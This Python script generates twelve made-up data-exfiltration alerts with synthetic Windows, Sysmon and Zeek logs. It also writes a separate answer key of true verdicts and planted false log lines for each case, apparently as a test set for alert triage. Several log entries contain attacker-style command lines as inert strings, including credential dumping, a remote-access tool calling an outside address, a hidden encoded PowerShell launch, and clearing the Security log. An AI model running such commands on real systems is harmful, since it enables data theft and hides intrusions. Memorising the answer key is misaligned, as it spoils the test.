"""Writes the 12 made-up alerts, their true answers and their false lines to src/witnesscheck/data/.

The truth sits in its own file: nothing in a log line says what the right verdict is.
Run from the project folder: python tools/make_alerts.py
"""

import json
from datetime import datetime, timedelta
from pathlib import Path

OUT = Path(__file__).resolve().parent.parent / "src" / "witnesscheck" / "data"

SERVERS = {"FS01": "192.0.2.10", "BK02": "198.51.100.20", "WEB03": "198.51.100.30"}
INVENTORY = [
    "FS01 192.0.2.10: file server and name server, inside the office",
    "BK02 198.51.100.20: the firm's off-site backup store, outside the office network",
    "WEB03 198.51.100.30: the firm's own server at a second site, outside the office network",
    "SENSOR-1: a network sensor beside the office network; desk computers cannot write to its log",
    ("Normal night jobs: account svc-backup backs desk computers up to BK02; the task scheduler runs "
     "officesync.exe to copy a person's files to WEB03. Moves of data by hand are announced in the change list."),
]
SCHED = r"C:\Windows\System32\svchost.exe"
EXPLORER = r"C:\Windows\explorer.exe"
BACKUP = r"C:\Program Files\NightlyBackup\backup.exe"
EDGE = r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"


class Night:
    def __init__(self, day, desk, ip):
        self.day, self.desk, self.ip = day, desk, ip
        self.server, self.desklog, self.sensor = [], [], []
        self.n = 0

    def t(self, hm, shift=0):
        at = datetime.fromisoformat(f"{self.day}T{hm if len(hm) > 5 else hm + ':00'}") + timedelta(seconds=shift)
        return at.strftime("%Y-%m-%dT%H:%M:%SZ")

    def guid(self):
        self.n += 1
        return f"{{{self.desk.lower().replace('-', '')}-{self.n * 37:04d}}}"

    # Windows 4624, written by the computer that was accessed
    def signin(self, hm, on, user, frm="DESK", ip=None, kind=3, domain="OFFICE", into=None):
        into = self.server if into is None else into
        into.append({
            "EventID": 4624, "TimeCreated": self.t(hm), "Computer": on, "TargetUserName": user,
            "TargetDomainName": domain, "LogonType": kind, "IpAddress": ip or self.ip,
            "WorkstationName": self.desk if frm == "DESK" else frm,
        })

    # Sysmon event 1, written by the desk computer
    def run(self, hm, image, cmd, user, parent=EXPLORER, guid=None, pid=0, shift=0, into=None):
        guid = guid or self.guid()
        pid = pid or 2000 + self.n * 112
        (self.desklog if into is None else into).append({
            "EventID": 1, "UtcTime": self.t(hm, shift), "Computer": self.desk, "ProcessGuid": guid,
            "ProcessId": pid, "Image": image, "CommandLine": cmd, "User": user, "ParentImage": parent,
        })
        return guid, pid

    # Sysmon event 3, written by the desk computer
    def net(self, hm, proc, image, user, dst, port=443, shift=0, into=None):
        (self.desklog if into is None else into).append({
            "EventID": 3, "UtcTime": self.t(hm, shift), "Computer": self.desk, "ProcessGuid": proc[0],
            "ProcessId": proc[1], "Image": image, "User": user, "Initiated": True,
            "SourceIp": self.ip, "DestinationIp": dst, "DestinationPort": port, "Protocol": "tcp",
        })

    # Zeek conn.log, written by the sensor
    def conn(self, hm, dst, sent, got, port=443, dur=1.5, src=None, service="ssl", into=None):
        into = self.sensor if into is None else into
        into.append({
            "ts": self.t(hm), "uid": f"C{self.desk[-2:]}{len(into) * 53 + 11:04d}{int(hm[3:5]):02d}",
            "id.orig_h": src or self.ip, "id.orig_p": 49200 + len(into) * 7, "id.resp_h": dst,
            "id.resp_p": port, "proto": "udp" if port == 53 else "tcp", "service": service,
            "duration": dur, "orig_bytes": sent, "resp_bytes": got, "conn_state": "SF", "missed_bytes": 0,
        })

    def background(self, other_user="sales2", other_desk="DESK-07", other_ip="192.0.2.57"):
        """Ordinary night traffic that every alert has."""
        self.signin("00:12", "FS01", other_user, frm=other_desk, ip=other_ip)
        self.signin("00:47", "FS01", "svc-av", frm="FS01", ip="192.0.2.10", kind=5)
        self.signin("03:05", "FS01", other_user, frm=other_desk, ip=other_ip)
        self.signin("03:30", "BK02", "svc-monitor", frm="FS01", ip="192.0.2.10")
        av = self.run("00:15", r"C:\Program Files\AV\avupdate.exe", "avupdate.exe /quiet",
                      r"NT AUTHORITY\SYSTEM", SCHED)
        self.net("00:15:20", av, r"C:\Program Files\AV\avupdate.exe", r"NT AUTHORITY\SYSTEM", "203.0.113.8")
        self.run("00:40", r"C:\Windows\System32\taskhostw.exe", "taskhostw.exe", r"NT AUTHORITY\SYSTEM", SCHED)
        self.conn("00:15:20", "203.0.113.8", 2100, 384000)
        self.conn("00:30", "192.0.2.10", 74, 130, port=53, dur=0.01, service="dns")
        self.conn("01:10", "192.0.2.10", 81, 142, port=53, dur=0.01, service="dns")
        self.conn("01:20", "203.0.113.77", 1900, 8800, src=other_ip)
        self.conn("03:00", "192.0.2.10", 70, 120, port=53, dur=0.01, service="dns")
        self.signin("00:05", "FS01", "svc-print", frm="FS01", ip="192.0.2.10", kind=5)
        self.signin("02:40", "FS01", "svc-av", frm="FS01", ip="192.0.2.10", kind=5)
        self.run("00:05", r"C:\Windows\System32\wuauclt.exe", "wuauclt.exe /detectnow", r"NT AUTHORITY\SYSTEM", SCHED)
        self.run("02:45", r"C:\Windows\System32\defrag.exe", "defrag.exe C: /O", r"NT AUTHORITY\SYSTEM", SCHED)
        self.conn("00:05", "192.0.2.10", 77, 133, port=53, dur=0.01, service="dns")
        self.conn("02:45", "203.0.113.8", 1800, 2400)


def finish(night, aid, title, dst, sent, start, end, truth, why, false, announced=""):
    return {
        "alert": {
            "id": aid, "title": title, "desk": night.desk, "desk_ip": night.ip, "dst": dst,
            "bytes": sent, "day": night.day, "from": start, "to": end, "announced": announced,
            "inventory": INVENTORY,
            "logs": {"signins": night.server, "programs": night.desklog, "connections": night.sensor},
            "false": false,
        },
        "truth": {"verdict": truth, "why": why},
    }


def false_lines(night, desk=None, server=None, sensor=None):
    """One hand-written false line for each writer: the most harmful the case writer could think of."""
    out = {}
    for name, build in (("signins", server), ("programs", desk), ("connections", sensor)):
        box = []
        build(box)
        assert len(box) == 1
        out[name] = box[0]
    return out


def gb(n):
    return int(n * 1_000_000_000)


def a01():
    n = Night("2026-03-03", "DESK-14", "192.0.2.64")
    n.background()
    u = r"OFFICE\svc-backup"
    n.signin("02:00:05", "BK02", "svc-backup")
    n.signin("01:05", "FS01", "design1", kind=3)
    p = n.run("02:00", BACKUP, "backup.exe /job:nightly /to:198.51.100.20", u, SCHED)
    n.net("02:00:06", p, BACKUP, u, "198.51.100.20")
    n.run("02:24", r"C:\Windows\System32\conhost.exe", "conhost.exe 0x4", u, BACKUP)
    n.conn("02:00:06", "198.51.100.20", gb(4.2), 91000, dur=1310.0)
    return finish(
        n, "a01", "DESK-14 sent 4.2 GB to an outside address at 02:00", "198.51.100.20", gb(4.2), "02:00", "02:22",
        "harmless", "The nightly backup to the firm's own off-site store, which also recorded it.",
        false_lines(
            n,
            desk=lambda b: n.run("01:59", r"C:\Users\Public\syncx.exe", "syncx.exe -q -h 203.0.113.9",
                                 r"OFFICE\design1", SCHED, into=b),
            server=lambda b: n.signin("01:58", "FS01", "design1", frm="unknown-pc", ip="203.0.113.9",
                                      kind=3, into=b),
            sensor=lambda b: n.conn("02:01", "203.0.113.9", gb(3.9), 40000, dur=900.0, into=b),
        ),
    )


def a02():
    n = Night("2026-03-05", "DESK-09", "192.0.2.59")
    n.background()
    u = r"OFFICE\design1"
    n.signin("01:41", "FS01", "design1")
    n.signin("01:49", "FS01", "design1")
    p = n.run("01:58", r"C:\Users\design1\AppData\Local\Temp\syncagent.exe", "syncagent.exe --silent", u,
              r"C:\Program Files\Microsoft Office\WINWORD.EXE")
    n.run("01:40", r"C:\Program Files\Microsoft Office\WINWORD.EXE", "WINWORD.EXE invoice_0305.docm", u)
    n.net("01:59", p, r"C:\Users\design1\AppData\Local\Temp\syncagent.exe", u, "203.0.113.44")
    n.conn("01:59", "203.0.113.44", gb(3.8), 22000, dur=1240.0)
    return finish(
        n, "a02", "DESK-09 sent 3.8 GB to an outside address at 02:00", "203.0.113.44", gb(3.8), "01:59", "02:20",
        "break-in", "A program in a temporary folder, started from a document, sent the data to an unknown address.",
        false_lines(
            n,
            desk=lambda b: n.run("01:57", BACKUP, "backup.exe /job:nightly /to:203.0.113.44 (approved by IT, "
                                 "starts syncagent.exe)", r"OFFICE\svc-backup", SCHED, into=b),
            server=lambda b: n.signin("01:57", "BK02", "svc-backup", into=b),
            sensor=lambda b: n.conn("01:59", "198.51.100.20", gb(3.8), 90000, dur=1240.0, into=b),
        ),
    )


def a03():
    n = Night("2026-03-07", "DESK-03", "192.0.2.53")
    n.background()
    u = r"OFFICE\admin-it"
    n.signin("01:28", "FS01", "admin-it")
    n.signin("01:31", "BK02", "admin-it")
    c = n.run("01:30", r"C:\Windows\System32\cmd.exe", "cmd.exe", u)
    p = n.run("01:34", r"C:\Windows\System32\Robocopy.exe",
              r"robocopy \\FS01\archive \\198.51.100.20\archive /E /LOG:change-118.log", u,
              r"C:\Windows\System32\cmd.exe")
    n.net("01:34:10", p, r"C:\Windows\System32\Robocopy.exe", u, "198.51.100.20", 445)
    assert c
    n.conn("01:34:10", "198.51.100.20", gb(11.5), 310000, port=445, dur=2900.0, service="smb")
    return finish(
        n, "a03", "DESK-03 sent 11.5 GB to an outside address at 01:34", "198.51.100.20", gb(11.5), "01:34", "02:22",
        "harmless", "An administrator moved the old archive to the off-site store, as the change list announced.",
        false_lines(
            n,
            desk=lambda b: n.run("01:33", r"C:\Users\Public\kvc.exe", "kvc.exe --dump-credentials", u,
                                 r"C:\Windows\System32\cmd.exe", into=b),
            server=lambda b: n.signin("01:27", "FS01", "admin-it", frm="unknown-pc", ip="203.0.113.150",
                                      kind=10, into=b),
            sensor=lambda b: n.conn("01:40", "203.0.113.150", gb(6.0), 12000, dur=700.0, into=b),
        ),
        announced="Change list, entry 118: admin-it moves the old archive from FS01 to BK02, 7 March 01:00 to 04:00.",
    )


def a04():
    n = Night("2026-03-09", "DESK-11", "192.0.2.61")
    n.background()
    u = r"OFFICE\sales1"
    n.signin("01:36", "FS01", "sales1")
    p = n.run("01:35", EDGE, "msedge.exe", u)
    n.net("01:52", p, EDGE, u, "203.0.113.120")
    n.run("01:50", r"C:\Program Files\Microsoft Office\EXCEL.EXE", "EXCEL.EXE pricelist.xlsx", u)
    n.conn("01:52", "203.0.113.120", gb(1.9), 61000, dur=610.0)
    return finish(
        n, "a04", "DESK-11 sent 1.9 GB to an outside address at 01:52", "203.0.113.120", gb(1.9), "01:52", "02:03",
        "person", "A signed-in person uploaded with the browser to a site nobody has on record. The lines cannot "
        "say whether that was allowed.",
        false_lines(
            n,
            desk=lambda b: n.run("01:51", BACKUP, "backup.exe /job:nightly /to:203.0.113.120", r"OFFICE\svc-backup",
                                 SCHED, into=b),
            server=lambda b: n.signin("01:51", "BK02", "svc-backup", into=b),
            sensor=lambda b: n.conn("01:53", "198.51.100.20", gb(1.9), 60000, dur=600.0, into=b),
        ),
    )


def a05():
    n = Night("2026-03-11", "DESK-16", "192.0.2.66")
    n.background()
    u = r"OFFICE\accounts1"
    n.signin("01:12", "FS01", "accounts1")
    img = r"C:\ProgramData\wupd\wupd.exe"
    n.run("01:08", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
          "powershell.exe -w hidden -enc SQBuAHYA", u, r"C:\Program Files\Microsoft Office\OUTLOOK.EXE")
    p = n.run("01:14", img, "wupd.exe", u, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")
    n.net("01:15", p, img, u, "203.0.113.201", 443)
    for i in range(9):
        n.conn(f"{1 + (20 + i * 7) // 60:02d}:{(20 + i * 7) % 60:02d}", "203.0.113.201", 48_000_000 + i * 1000,
               4200, dur=20.0)
    return finish(
        n, "a05", "DESK-16 sent 0.4 GB to an outside address in small pieces", "203.0.113.201", 432_036_000,
        "01:20", "02:17", "break-in",
        "A hidden script started from the mail program ran a program that sent data out in small pieces.",
        false_lines(
            n,
            desk=lambda b: n.run("01:13", img, "wupd.exe /windows-update-telemetry signed:Microsoft", 
                                 r"NT AUTHORITY\SYSTEM", SCHED, into=b),
            server=lambda b: n.signin("01:11", "FS01", "svc-update", into=b),
            sensor=lambda b: n.conn("01:21", "203.0.113.201", 900, 48_000_000, dur=20.0, into=b),
        ),
    )


def a06():
    n = Night("2026-03-13", "DESK-14", "192.0.2.64")
    n.background()
    u = r"OFFICE\svc-backup"
    ahead = 240
    n.signin("02:15:04", "BK02", "svc-backup")
    n.signin("01:40", "FS01", "design1")
    p = n.run("02:15", BACKUP, "backup.exe /job:weekly /to:198.51.100.20", u, SCHED, shift=ahead)
    n.net("02:15:05", p, BACKUP, u, "198.51.100.20", shift=ahead)
    n.run("01:38", EXPLORER, "explorer.exe", r"OFFICE\design1", r"C:\Windows\System32\userinit.exe", shift=ahead)
    n.conn("02:15:05", "198.51.100.20", gb(6.7), 120000, dur=1900.0)
    return finish(
        n, "a06", "DESK-14 sent 6.7 GB to an outside address at 02:15", "198.51.100.20", gb(6.7), "02:15", "02:47",
        "harmless", "The weekly backup. The desk computer's clock runs four minutes ahead of the others.",
        false_lines(
            n,
            desk=lambda b: n.run("02:12", r"C:\Users\design1\Downloads\uploader.exe", "uploader.exe 203.0.113.33",
                                 r"OFFICE\design1", into=b),
            server=lambda b: n.signin("02:11", "FS01", "design1", frm="unknown-pc", ip="203.0.113.33", into=b),
            sensor=lambda b: n.conn("02:16", "203.0.113.33", gb(5.1), 30000, dur=1500.0, into=b),
        ),
    )


def a07():
    n = Night("2026-03-15", "DESK-12", "192.0.2.62")
    n.background()
    u = r"OFFICE\sales2"
    n.signin("01:44", "FS01", "svc-av-admin")
    n.signin("01:46", "FS01", "svc-av-admin")
    seven = r"C:\Users\Public\7z.exe"
    n.run("01:47", seven, r"7z.exe a -p C:\Users\Public\h.7z \\FS01\hr", r"OFFICE\svc-av-admin",
          r"C:\Windows\System32\cmd.exe")
    n.run("01:46", r"C:\Windows\System32\cmd.exe", "cmd.exe", r"OFFICE\svc-av-admin",
          r"C:\Windows\System32\PSEXESVC.exe")
    # nothing from the desk computer between 01:53 and 02:03
    n.run("01:53", r"C:\Windows\System32\timeout.exe", "timeout 600", r"OFFICE\svc-av-admin",
          r"C:\Windows\System32\cmd.exe")
    n.run("02:03", r"C:\Windows\System32\cmd.exe", r"cmd /c del C:\Users\Public\h.7z", r"OFFICE\svc-av-admin",
          r"C:\Windows\System32\cmd.exe")
    assert u
    n.conn("01:55", "203.0.113.66", gb(2.6), 18000, dur=420.0)
    return finish(
        n, "a07", "DESK-12 sent 2.6 GB to an outside address at 01:55", "203.0.113.66", gb(2.6), "01:55", "02:02",
        "break-in", "A service account packed the staff files with a password and the data left while the desk "
        "computer's log is silent.",
        false_lines(
            n,
            desk=lambda b: n.run("01:54", BACKUP, "backup.exe /job:nightly /source:h.7z /to:203.0.113.66",
                                 r"OFFICE\svc-backup", SCHED, into=b),
            server=lambda b: n.signin("01:43", "BK02", "svc-av-admin", into=b),
            sensor=lambda b: n.conn("01:55", "198.51.100.20", gb(2.6), 70000, dur=420.0, into=b),
        ),
    )


def a08():
    n = Night("2026-03-17", "DESK-18", "192.0.2.68")
    n.background()
    img = r"C:\Program Files\OfficeSync\officesync.exe"
    u = r"DESK-18\frontdesk"
    # another person, another computer, the same account name
    n.signin("01:50", "FS01", "frontdesk", frm="DESK-05", ip="192.0.2.55", domain="DESK-05", kind=3)
    n.signin("01:57", "FS01", "frontdesk", frm="DESK-05", ip="192.0.2.55", domain="DESK-05", kind=3)
    n.signin("02:05:03", "WEB03", "svc-sync", kind=3)
    p = n.run("02:05", img, "officesync.exe --site https://198.51.100.30/sync", u, SCHED)
    n.net("02:05:04", p, img, u, "198.51.100.30")
    n.run("01:00", r"C:\Windows\System32\taskhostw.exe", "taskhostw.exe", u, SCHED)
    n.conn("02:05:04", "198.51.100.30", gb(1.2), 45000, dur=380.0)
    n.conn("01:50", "192.0.2.10", 5100, 9100, port=445, dur=40.0, src="192.0.2.55", service="smb")
    return finish(
        n, "a08", "DESK-18 sent 1.2 GB to an outside address at 02:05", "198.51.100.30", gb(1.2), "02:05", "02:12",
        "harmless", "The scheduled file sync to the firm's own second site. The other 'frontdesk' is a different "
        "account on a different computer.",
        false_lines(
            n,
            desk=lambda b: n.run("02:03", r"C:\Users\frontdesk\AppData\Roaming\rat.exe", "rat.exe -c 203.0.113.5", u,
                                 into=b),
            server=lambda b: n.signin("02:04", "WEB03", "frontdesk", frm="unknown-pc", ip="203.0.113.5",
                                      domain="DESK-18", kind=10, into=b),
            sensor=lambda b: n.conn("02:06", "203.0.113.5", gb(0.9), 20000, dur=300.0, into=b),
        ),
    )


def a09():
    n = Night("2026-03-19", "DESK-20", "192.0.2.70")
    n.background()
    u = r"OFFICE\admin-it"
    n.signin("01:51", "FS01", "admin-it")
    n.signin("02:02", "WEB03", "admin-it")
    curl = r"C:\Windows\System32\curl.exe"
    zipper = r"C:\Windows\System32\tar.exe"
    n.run("01:53", zipper, r"tar.exe -czf C:\Windows\Temp\c.tgz \\FS01\clients", u,
          r"C:\Windows\System32\wsmprovhost.exe")
    p = n.run("02:02", curl, r"curl.exe -T C:\Windows\Temp\c.tgz https://198.51.100.30/assets/", u,
              r"C:\Windows\System32\wsmprovhost.exe")
    n.net("02:02:05", p, curl, u, "198.51.100.30")
    n.run("02:14", r"C:\Windows\System32\wevtutil.exe", "wevtutil.exe cl Security", u,
          r"C:\Windows\System32\wsmprovhost.exe")
    n.conn("01:49", "192.0.2.64", 8800, 5200, port=5985, dur=1500.0, src="192.0.2.57", service="http")
    n.conn("02:02:05", "198.51.100.30", gb(5.5), 2100, dur=640.0)
    return finish(
        n, "a09", "DESK-20 sent 5.5 GB to an outside address at 02:02", "198.51.100.30", gb(5.5), "02:02", "02:13",
        "break-in", "A remote session used an administrator account to pack the client files, put them on the "
        "firm's web server where they can be fetched, and clear the log.",
        false_lines(
            n,
            desk=lambda b: n.run("02:00", BACKUP, "backup.exe /job:nightly /to:198.51.100.30", r"OFFICE\svc-backup",
                                 SCHED, into=b),
            server=lambda b: n.signin("02:00", "WEB03", "svc-backup", into=b),
            sensor=lambda b: n.conn("02:03", "198.51.100.20", gb(5.5), 66000, dur=640.0, into=b),
        ),
    )


def a10():
    n = Night("2026-03-21", "DESK-08", "192.0.2.58")
    n.background()
    img = r"C:\Program Files\OfficeSync\officesync.exe"
    u = r"OFFICE\design2"
    n.signin("01:59:02", "WEB03", "design2")
    n.signin("00:55", "FS01", "design2")
    # process number 4120 is used twice: first by a script host that ends, later by the sync
    n.run("00:52", r"C:\Windows\System32\wscript.exe", "wscript.exe logon-drive-map.vbs", u, pid=4120)
    p = n.run("01:59", img, "officesync.exe --site https://198.51.100.30/sync", u, SCHED, pid=4120)
    n.net("01:59:03", p, img, u, "198.51.100.30")
    n.run("00:50", EXPLORER, "explorer.exe", u, r"C:\Windows\System32\userinit.exe")
    n.conn("01:59:03", "198.51.100.30", gb(2.3), 52000, dur=560.0)
    return finish(
        n, "a10", "DESK-08 sent 2.3 GB to an outside address at 01:59", "198.51.100.30", gb(2.3), "01:59", "02:09",
        "harmless", "The scheduled file sync to the firm's own second site. An earlier program had the same "
        "process number.",
        false_lines(
            n,
            desk=lambda b: n.run("01:57", r"C:\Windows\System32\wscript.exe", "wscript.exe steal.vbs 203.0.113.18",
                                 u, into=b),
            server=lambda b: n.signin("01:56", "WEB03", "design2", frm="unknown-pc", ip="203.0.113.18", kind=10,
                                      into=b),
            sensor=lambda b: n.conn("02:00", "203.0.113.18", gb(2.0), 15000, dur=500.0, into=b),
        ),
    )


def a11():
    n = Night("2026-03-23", "DESK-06", "192.0.2.56")
    n.background()
    u = r"OFFICE\accounts2"
    n.signin("01:21", "FS01", "accounts2")
    n.signin("01:33", "WEB03", "accounts2")
    e = n.run("01:25", EXPLORER, "explorer.exe", u, r"C:\Windows\System32\userinit.exe")
    n.net("01:33:20", e, EXPLORER, u, "198.51.100.30", 445)
    n.run("01:30", r"C:\Program Files\Microsoft Office\EXCEL.EXE", "EXCEL.EXE yearend.xlsx", u)
    n.conn("01:33:20", "198.51.100.30", gb(3.1), 70000, port=445, dur=820.0, service="smb")
    return finish(
        n, "a11", "DESK-06 sent 3.1 GB to an outside address at 01:33", "198.51.100.30", gb(3.1), "01:33", "01:47",
        "person", "A signed-in person copied files by hand to the firm's second site at night. No job and no "
        "announcement covers it.",
        false_lines(
            n,
            desk=lambda b: n.run("01:32", BACKUP, "backup.exe /job:nightly /to:198.51.100.30", r"OFFICE\svc-backup",
                                 SCHED, into=b),
            server=lambda b: n.signin("01:32", "WEB03", "svc-backup", into=b),
            sensor=lambda b: n.conn("01:34", "198.51.100.20", gb(3.1), 60000, dur=800.0, into=b),
        ),
    )


def a12():
    n = Night("2026-03-25", "DESK-15", "192.0.2.65")
    n.background()
    u = r"OFFICE\sales1"
    fake = r"C:\Users\Public\svchost.exe"
    n.signin("01:38", "FS01", "sales1")
    n.signin("01:39", "FS01", "sales1")
    p = n.run("01:56", fake, r"svchost.exe copy \\FS01\sales remote:drop --config C:\Users\Public\r.conf", u,
              r"C:\Windows\System32\cmd.exe")
    n.run("01:55", r"C:\Windows\System32\cmd.exe", "cmd.exe /c start", u, r"C:\Windows\System32\mshta.exe")
    n.net("01:56:04", p, fake, u, "203.0.113.90")
    n.conn("01:56:04", "203.0.113.90", gb(4.8), 33000, dur=1500.0)
    return finish(
        n, "a12", "DESK-15 sent 4.8 GB to an outside address at 01:56", "203.0.113.90", gb(4.8), "01:56", "02:21",
        "break-in", "A copy tool under a system program's name, in a public folder, sent the sales share out.",
        false_lines(
            n,
            desk=lambda b: n.run("01:54", BACKUP, "backup.exe /job:nightly --uses svchost.exe /to:203.0.113.90",
                                 r"OFFICE\svc-backup", SCHED, into=b),
            server=lambda b: n.signin("01:54", "BK02", "svc-backup", into=b),
            sensor=lambda b: n.conn("01:56", "198.51.100.20", gb(4.8), 88000, dur=1500.0, into=b),
        ),
    )


def in_time_order(logs):
    for lines in logs.values():
        lines.sort(key=lambda x: x.get("TimeCreated") or x.get("UtcTime") or x["ts"])


def main():
    cases = [f() for f in (a01, a02, a03, a04, a05, a06, a07, a08, a09, a10, a11, a12)]
    for c in cases:
        total = sum(len(v) for v in c["alert"]["logs"].values())
        assert 20 <= total <= 40, (c["alert"]["id"], total)
    for c in cases:
        in_time_order(c["alert"]["logs"])
    OUT.mkdir(parents=True, exist_ok=True)
    (OUT / "alerts.json").write_text(json.dumps([c["alert"] for c in cases], indent=1) + "\n")
    truth = {c["alert"]["id"]: c["truth"] for c in cases}
    (OUT / "truth.json").write_text(json.dumps(truth, indent=1) + "\n")
    print({c["alert"]["id"]: sum(len(v) for v in c["alert"]["logs"].values()) for c in cases})


if __name__ == "__main__":
    main()
